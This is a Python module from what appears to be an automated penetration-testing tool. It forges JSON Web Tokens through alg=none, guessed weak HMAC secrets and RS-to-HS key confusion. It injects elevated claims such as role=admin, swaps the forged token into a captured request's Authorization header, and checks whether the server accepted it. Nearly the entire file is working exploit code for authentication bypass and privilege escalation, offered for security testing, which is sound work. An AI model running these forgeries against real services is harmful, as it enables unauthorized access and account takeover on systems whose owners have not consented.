"""Forge JWTs for the classic verification bypasses — as real PoCs.

The :mod:`~pentagent.auth.jwt_audit` pass *flags* weak JWT handling; this turns
a flag into a proof. It mints the forged tokens an attacker would try and swaps
them into a captured request, so the forgery can be replayed through OPTIC as a
marked PoC and judged by whether the server accepts it.

Forgeries implemented (all stdlib — no PyJWT):

- **alg=none** — re-encode with ``"alg":"none"`` and an empty signature. A
  verifier that honours ``none`` accepts arbitrary claims.
- **HS with a known/guessed secret** — HMAC-sign with a candidate secret; a
  weak secret means minting valid tokens at will.
- **RS→HS key confusion** — take an asymmetric (RS/ES) token and HMAC-sign the
  claims with the *public key* as the HS secret. A verifier that accepts HS
  with its public key is bypassed.

Claims can be tampered in the same step (e.g. elevate ``role``/``admin``), so a
single forged token both bypasses the signature and escalates. Pure and
dependency-light: a forged token is just bytes until something sends it, and
nothing here sends.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re

from .jwt_audit import decode_jwt

_HS_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

# A few throwaway-weak secrets worth trying automatically.
COMMON_HS_SECRETS = ("secret", "password", "changeme", "key", "jwt", "admin",
                     "your-256-bit-secret", "")


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


def _b64url_json(obj: dict) -> str:
    return b64url(json.dumps(obj, separators=(",", ":"), sort_keys=False).encode())


def _apply_claims(payload: dict, claims: dict | None) -> dict:
    out = dict(payload)
    if claims:
        out.update(claims)
    return out


def sign_hs(header: dict, payload: dict, secret: str | bytes, alg: str = "HS256") -> str:
    """Return a full HS-signed JWT for the given header/payload."""
    algfn = _HS_ALGS.get(alg.upper())
    if algfn is None:
        raise ValueError(f"unsupported HS alg {alg!r}")
    h = dict(header)
    h["alg"] = alg.upper()
    signing_input = f"{_b64url_json(h)}.{_b64url_json(payload)}".encode()
    key = secret.encode() if isinstance(secret, str) else secret
    sig = hmac.new(key, signing_input, algfn).digest()
    return f"{signing_input.decode()}.{b64url(sig)}"


def forge_alg_none(token: str, *, claims: dict | None = None) -> str | None:
    """Re-encode ``token`` with ``alg=none`` and an empty signature."""
    decoded = decode_jwt(token)
    if decoded is None:
        return None
    header, payload = decoded
    h = dict(header)
    h["alg"] = "none"
    payload = _apply_claims(payload, claims)
    return f"{_b64url_json(h)}.{_b64url_json(payload)}."


def forge_hs_secret(token: str, secret: str | bytes, *, claims: dict | None = None,
                    alg: str = "HS256") -> str | None:
    """Re-sign ``token`` (claims optionally tampered) with an HMAC secret."""
    decoded = decode_jwt(token)
    if decoded is None:
        return None
    header, payload = decoded
    return sign_hs(header, _apply_claims(payload, claims), secret, alg=alg)


def forge_key_confusion(token: str, public_key_pem: str | bytes, *,
                        claims: dict | None = None, alg: str = "HS256") -> str | None:
    """RS→HS key confusion: HMAC-sign the claims using the RSA/EC *public key*
    (the verifier's own key) as the HS secret."""
    decoded = decode_jwt(token)
    if decoded is None:
        return None
    header, payload = decoded
    key = public_key_pem.encode() if isinstance(public_key_pem, str) else public_key_pem
    return sign_hs(header, _apply_claims(payload, claims), key, alg=alg)


def forge_variants(token: str, *, public_key_pem: str | bytes | None = None,
                   secrets: tuple[str, ...] | None = None,
                   claims: dict | None = None) -> list[tuple[str, str]]:
    """Return labelled forged tokens to try against a target, cheapest first.

    ``claims`` (e.g. ``{"role": "admin"}``) are applied to every variant so the
    forgery both bypasses the signature and escalates. Order: alg=none, then
    each candidate HS secret, then RS→HS key confusion when a public key is
    supplied.
    """
    out: list[tuple[str, str]] = []
    none_tok = forge_alg_none(token, claims=claims)
    if none_tok:
        out.append(("alg-none", none_tok))
    for s in (secrets if secrets is not None else COMMON_HS_SECRETS):
        t = forge_hs_secret(token, s, claims=claims)
        if t:
            out.append((f"hs-secret:{s or '<empty>'}", t))
    if public_key_pem:
        t = forge_key_confusion(token, public_key_pem, claims=claims)
        if t:
            out.append(("rs-to-hs-key-confusion", t))
    return out


_BEARER_RE = re.compile(r"(authorization:\s*bearer\s+)([A-Za-z0-9._\-]+)", re.IGNORECASE)


def swap_bearer(raw_request: str, new_token: str) -> str:
    """Replace the token in an ``Authorization: Bearer <jwt>`` header of a raw
    HTTP request with ``new_token`` (case-insensitive; keeps the header's
    existing prefix). Returns the request unchanged if no bearer is present."""
    return _BEARER_RE.sub(lambda m: f"{m.group(1)}{new_token}", raw_request, count=1)


def looks_authorized(status: int | None, body: str = "") -> bool:
    """Coarse heuristic for whether a forged request was accepted: a 2xx/3xx
    status and no obvious auth-failure marker in the body."""
    if status is not None and not (200 <= status < 400):
        return False
    low = (body or "").lower()
    denied = ("unauthorized", "forbidden", "invalid token", "signature verification",
              "access denied", "please log in", "authentication required")
    return not any(d in low for d in denied)


__all__ = [
    "b64url",
    "sign_hs",
    "forge_alg_none",
    "forge_hs_secret",
    "forge_key_confusion",
    "forge_variants",
    "swap_bearer",
    "looks_authorized",
    "COMMON_HS_SECRETS",
]
